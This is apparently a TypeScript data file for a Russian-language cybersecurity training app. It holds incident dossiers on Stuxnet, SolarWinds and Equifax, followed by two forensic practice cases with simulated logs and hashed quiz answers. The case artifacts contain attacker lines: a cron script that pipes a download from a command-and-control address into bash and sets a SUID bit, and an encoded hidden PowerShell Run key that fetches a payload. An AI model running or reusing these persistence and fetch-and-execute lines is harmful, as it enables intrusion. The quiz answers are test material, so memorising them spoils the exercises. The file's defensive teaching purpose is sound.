import type { IncidentDossier, PracticeCase } from '../types';

export const DAILY_INCIDENT_DOSSIERS: IncidentDossier[] = [
  {
    id: 'dossier_stuxnet',
    title: 'ОПЕРАЦИЯ «ОЛИМПИЙСКИЕ ИГРЫ»: STUXNET',
    year: 2010,
    target: 'Ядерный объект в Натанзе (Иран), центрифуги обогащения урана IR-1',
    threatActor: 'Государственные спецслужбы (Equation Group / NSA & Unit 8200)',
    impact: 'Физическое разрушение ~1000 газовых центрифуг, отбросившее ядерную программу страны на несколько лет без объявления войны.',
    dossierSummary: 'Первое в истории кибероружие физического поражения. Червь преодолел воздушный зазор (Air-Gap) изолированного секретного объекта через зараженную флешку инженера и выборочно атаковал ПЛК Siemens Simatic S7-300.',
    rootCause: 'Использование связки из 4 неизвестных ранее уязвимостей нулевого дня (0-day), включая LNK-уязвимость ярлыков Windows (CVE-2010-2568), украденных цифровых сертификатов Realtek/JMicron и отсутствия проверки целостности прошивок промышленных контроллеров.',
    killChainSteps: [
      '1. Initial Access: Заражение через USB-накопитель сотрудника подрядной организации (обход Air-Gap).',
      '2. Execution: Эксплуатация 0-day в парсере иконок ярлыков .lnk проводника Windows без участия пользователя.',
      '3. Lateral Movement: Распространение по локальной сети через уязвимости RPC/SMB (MS08-067) и сетевые принтеры.',
      '4. Target Discovery: Сканирование сети на наличие специфического софта Siemens Step 7 и контроллеров частоты вращения.',
      '5. Physical Sabotage: Замена контрольного кода ПЛК с периодическим раскручиванием роторов центрифуг до критических скоростей с одновременной подменой данных датчиков для операторов мониторинга.'
    ],
    postMortemLessons: [
      'Изоляция сети (Air-Gap) не гарантирует 100% безопасность при наличии человеческого фактора и съемных носителей.',
      'Внедрение криптографической подписи прошивок и логики промышленных контроллеров (PLC code integrity verification).',
      'Ограничение и строгий запрет на подключение неавторизованных USB-устройств через Group Policy и физические блокираторы портов.',
      'Принцип независимой физической телеметрии: показания датчиков аварийного отключения должны дублироваться по отдельным аналоговым каналам.'
    ],
    verdictQuestion: {
      id: 'v_stuxnet',
      question: 'Какая критическая архитектурная иллюзия была разрушена атакой червя Stuxnet?',
      options: [
        'Иллюзия о том, что полная физическая изоляция сети (Air-Gap) защищает от целевых кибератак',
        'Иллюзия о надежности операционной системы Linux',
        'Иллюзия о невозможности отправки фишинговых писем',
        'Иллюзия о бесполезности антивирусного ПО'
      ],
      correctIndex: 0,
      explanation: 'Stuxnet доказал, что воздушный зазор (Air-Gap) легко преодолевается через цепочки поставок (Supply Chain) и доверенные съемные накопители сотрудников.',
      topicTags: ['air-gap', 'scada', 'stuxnet', 'supply-chain']
    }
  },
  {
    id: 'dossier_solarwinds',
    title: 'АТАКА НА ЦЕПОЧКУ ПОСТАВОК: SOLARWINDS SUNBURST',
    year: 2020,
    target: 'ПО Orion от SolarWinds, скомпрометировавшее Министерство финансов США, Госдеп, Microsoft, FireEye и более 18 000 организаций',
    threatActor: 'APT29 (Cozy Bear / СВР РФ)',
    impact: 'Один из крупнейших инцидентов кибершпионажа в истории. Злоумышленники месяцами имели скрытый доступ к стратегическим сетям мировых правительств.',
    dossierSummary: 'Злоумышленники внедрились в процесс непрерывной сборки ПО (CI/CD pipeline) компании SolarWinds и встроили бэкдор SUNBURST в официальное обновление программы мониторинга сетей Orion, подписанное легитимным цифровым сертификатом компании.',
    rootCause: 'Компрометация внутренних сборочных серверов (Build Pipeline) и слабая сегментация сред разработки, позволившая модифицировать исходный код прямо перед компиляцией.',
    killChainSteps: [
      '1. Initial Compromise: Проникновение в сеть SolarWinds через слабые учетные данные (включая печально известный пароль "solarwinds123" на стороннем ресурсе) и компрометацию учетных записей.',
      '2. Build Injection: Развертывание плагина Sunspot в среде сборки, который на лету подменял исходный код файла SolarWinds.Orion.Core.BusinessLayer.dll перед генерацией релиза.',
      '3. Supply Chain Distribution: Рассылка подписанного легитимным сертификатом вредоносного апдейта клиентам через штатный сервер обновлений.',
      '4. Stealth Command & Control: Бэкдор ожидал 2 недели перед активацией, проверял наличие защитных систем и маскировал C2-трафик под легитимный протокол Orion Improvement Program.'
    ],
    postMortemLessons: [
      'Внедрение концепции воспроизводимых и изолированных сборок (Hermetic & Reproducible Builds).',
      'Обязательное использование SBOM (Software Bill of Materials) для прозрачности компонентов цепочки поставок.',
      'Архитектура Zero Trust: даже доверенное корпоративное ПО мониторинга не должно иметь неограниченных сетевых прав на связь с внешним интернетом.'
    ],
    verdictQuestion: {
      id: 'v_solarwinds',
      question: 'Почему антивирусные системы и фаерволы тысяч компаний не заблокировали бэкдор SUNBURST при установке?',
      options: [
        'Вредоносный код был скомпилирован внутри официального обновления и подписан подлинным доверенным цифровым сертификатом разработчика',
        'Бэкдор был написан на ассемблере и весил 1 байт',
        'В компаниях были полностью отключены все средства защиты',
        'Атака проводилась исключительно через спутниковую связь'
      ],
      correctIndex: 0,
      explanation: 'Это классическая атака на цепочку поставок (Supply Chain): жертвы сами установили обновление, так как оно пришло по официальному каналу и имело валидную цифровую подпись доверенного вендора.',
      topicTags: ['supply-chain', 'cicd', 'solarwinds']
    }
  },
  {
    id: 'dossier_equifax',
    title: 'УТЕЧКА ВЕКА: КРЕДИТНОЕ БЮРО EQUIFAX',
    year: 2017,
    target: 'Кредитное бюро Equifax (утечка персональных данных 147 миллионов граждан: SSN, даты рождения, номера водительских прав и кредитных карт)',
    threatActor: 'Хакерская группировка 54-го исследовательского института НОАК (Китай)',
    impact: 'Убытки компании свыше $1.4 млрд в виде штрафов и судебных соглашений, отставка руководства.',
    dossierSummary: 'Атака началась с эксплуатации известной критической уязвимости в веб-фреймворке Apache Struts (CVE-2017-5638). Патч от разработчиков вышел за 2 месяца до взлома, но из-за отсутствия актуальной инвентаризации серверов портал споров не был обновлен.',
    rootCause: 'Полный провал управления уязвимостями (Patch Management) и отсутствие инвентаризации IT-активов. Внутренняя сеть не была сегментирована, а данные хранились в незашифрованном виде.',
    killChainSteps: [
      '1. Reconnaissance: Сканирование открытых IP-диапазонов на уязвимость Apache Struts Parser (CVE-2017-5638).',
      '2. Exploitation: Отправка специально сформированного заголовка Content-Type с OGNL-инъекцией, предоставившей удаленное выполнение кода (RCE) на веб-сервере.',
      '3. Privilege Escalation & Pivoting: Обнаружение на веб-сервере файла конфигурации с незашифрованными учетными данными администратора к десяткам внутренних баз данных.',
      '4. Data Exfiltration: Медленное скачивание гигабайтов конфиденциальных таблиц через зашифрованные каналы на протяжении 76 дней (установленный TLS-инспектор не работал из-за просроченного сертификата).'
    ],
    postMortemLessons: [
      'Непрерывная инвентаризация активов (Asset Discovery) — нельзя защитить то, о существовании чего вы не знаете.',
      'Строгий SLA на установку патчей безопасности для критических уязвимостей RCE (не более 48-72 часов).',
      'Запрет хранения открытых паролей в коде и конфигах веб-приложений (использование Vault / Secrets Manager).',
      'Мониторинг сертификатов на средствах инспекции трафика (просроченный сертификат ослепил систему обнаружения вторжений IDS на 9 месяцев).'
    ],
    verdictQuestion: {
      id: 'v_equifax',
      question: 'Какой ключевой фактор позволил злоумышленникам незаметно выкачивать терабайты данных из Equifax в течение 76 дней?',
      options: [
        'На средстве сетевой инспекции трафика просрочился SSL-сертификат, из-за чего IDS перестала расшифровывать исходящий трафик',
        'Злоумышленники физически вынесли жесткие диски из дата-центра',
        'Трафик маскировался под видеопоток YouTube',
        'В дата-центре было отключено электричество'
      ],
      correctIndex: 0,
      explanation: 'Сенсоры IDS не анализировали трафик, потому что внутренний сертификат расшифровки истек за 9 месяцев до атаки и никто не обратил на это внимания.',
      topicTags: ['ids', 'tls-inspection', 'patch-management']
    }
  }
];

export const READY_MADE_PRACTICE_CASES: PracticeCase[] = [
  {
    id: 'case_linux_suid_cron',
    title: 'ДЕЛО №01: «ПРИЗРАК В CRON» (Linux Privilege Escalation & Backdoor)',
    sectorId: 0,
    difficulty: 'Medium',
    targetSystem: 'Ubuntu 22.04 LTS (Хост: prod-db-replica-02)',
    scenario: 'SOC-аналитик зафиксировал подозрительную загрузку процессора на реплике базы данных. Администратор утверждает, что сервер никто не трогал. Необходимо провести криминалистический анализ хоста, выявить точку закрепления злоумышленника, найти вредоносный бинарник и сформировать отчет.',
    artifactsLogs: [
      {
        filename: '/var/log/auth.log',
        content: `Oct 28 01:12:04 prod-db sshd[4401]: Accepted password for backup_svc from 185.220.101.5 port 55102 ssh2
Oct 28 01:12:15 prod-db sudo: pam_unix(sudo:auth): authentication failure; logname=backup_svc uid=1002 euid=0 tty=/dev/pts/0
Oct 28 01:14:22 prod-db su[4510]: Successful su for root by backup_svc
Oct 28 01:14:40 prod-db useradd[4555]: new user: name=dark_admin, UID=0, GID=0, home=/root, shell=/bin/bash`
      },
      {
        filename: '/etc/crontab',
        content: `# /etc/crontab: system-wide crontab
SHELL=/bin/sh
PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin

# m h dom mon dow user  command
17 *    * * *   root    cd / && run-parts --report /etc/cron.hourly
25 6    * * *   root    test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.daily )
*/10 *  * * *   root    /tmp/.hidden_daemon/syncer.sh > /dev/null 2>&1  # <-- [ПОДОЗРИТЕЛЬНАЯ ЗАПИСЬ!]`
      },
      {
        filename: '/tmp/.hidden_daemon/syncer.sh',
        content: `#!/bin/bash
# Network sync agent
chmod 4755 /usr/local/bin/net_diagnostic
curl -s http://185.220.101.5:8080/beacon?host=$(hostname) | bash`
      }
    ],
    tasks: [
      {
        id: 'task_c1_1',
        description: 'Какая скомпрометированная учетная запись использовалась для первоначального входа по SSH?',
        expectedHash: 'f91e0420ad2a538afeac602017127c990e291b40fc0f74c9e39aee59e701e423', // backup_svc
        hint: 'Посмотрите первую строку файла /var/log/auth.log'
      },
      {
        id: 'task_c1_2',
        description: 'Укажите полный путь к бинарному файлу, на который злоумышленник установил права SUID (4755) для закрепления привилегий.',
        expectedHash: '916eaa68bde02d493096d6fde63d7110e4019a3350999c0fd4606d91f165f9ea', // /usr/local/bin/net_diagnostic
        hint: 'Изучите скрипт в /tmp/.hidden_daemon/syncer.sh'
      },
      {
        id: 'task_c1_3',
        description: 'Какой C2 IP-адрес злоумышленника использовался для передачи команд через curl?',
        expectedHash: '902d1f2abee32c44c79c56f71c4e4f0c88187be53ce2844dbbdfd57c10e6f57b', // 185.220.101.5
        hint: 'Адрес указан в auth.log и в строке curl скрипта syncer.sh'
      }
    ]
  },
  {
    id: 'case_windows_registry_persistence',
    title: 'ДЕЛО №02: «АНАТЕМА В РЕЕСТРЕ» (Windows Persistence & Hidden Service)',
    sectorId: 0,
    difficulty: 'Easy',
    targetSystem: 'Windows Server 2022 Datacenter (Хост: WIN-CORP-AD01)',
    scenario: 'Сотрудник открыл фишинговое резюме кандидата в формате .xlsm с включенными макросами. Через 15 минут в SIEM пришел алерт о создании неизвестной службы. Проведите расследование кустов реестра и журналов безопасности.',
    artifactsLogs: [
      {
        filename: 'Security_Event_Log_EventID_7045.txt',
        content: `Log Name:      System
Source:        Service Control Manager
Event ID:      7045
Level:         Information
User:          SYSTEM
Description:
A new service was installed in the system.
Service Name:  WindowsDefenderUpdateAgent_Helper
Service File Name:  C:\\Users\\Public\\updater_helper.exe --silent --svc
Service Type:  user mode service
Service Start Type:  auto start
Service Account:  LocalSystem`
      },
      {
        filename: 'Registry_HKLM_Run_Dump.reg',
        content: `[HKEY_LOCAL_MACHINE\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run]
"SecurityHealth"="C:\\Windows\\system32\\SecurityHealthSystray.exe"
"OneDrive"="C:\\Program Files\\Microsoft OneDrive\\OneDrive.exe /background"
"WinUpdateAgent"="powershell.exe -WindowStyle Hidden -Enc aQB3AHIAIAAtAHUAcgBpACAAaAB0AHQAcAA6AC8ALwBtAGEAbABpAGMAaQBvAHUAcwAuAHgAeQB6AC8AcABheQBsAG8AYQBkAA=="`
      }
    ],
    tasks: [
      {
        id: 'task_c2_1',
        description: 'Какое имя носит вредоносная служба, установленная в системе (Event ID 7045)?',
        expectedHash: 'a751702d22df0f48ca2a23be1b0b8bbc66ce8a3d8a15c8f4583b2dcc38e0ca50', // WindowsDefenderUpdateAgent_Helper
        hint: 'Посмотрите поле Service Name в логе'
      },
      {
        id: 'task_c2_2',
        description: 'Какой вредоносный бинарник исполняется от имени LocalSystem?',
        expectedHash: 'de2b29779b74d40b12c386568cb3885d28a3f98fd5ae82bcd74bdbeee549af23', // C:\Users\Public\updater_helper.exe
        acceptedHashes: [
          'de2b29779b74d40b12c386568cb3885d28a3f98fd5ae82bcd74bdbeee549af23',
          '4c06500b42e0854c5fc68c8fb2e3330e1dadf6146f27dddbc37a8ed99fd392a6' // c:/users/public/updater_helper.exe
        ],
        hint: 'Поле Service File Name'
      }
    ]
  }
];
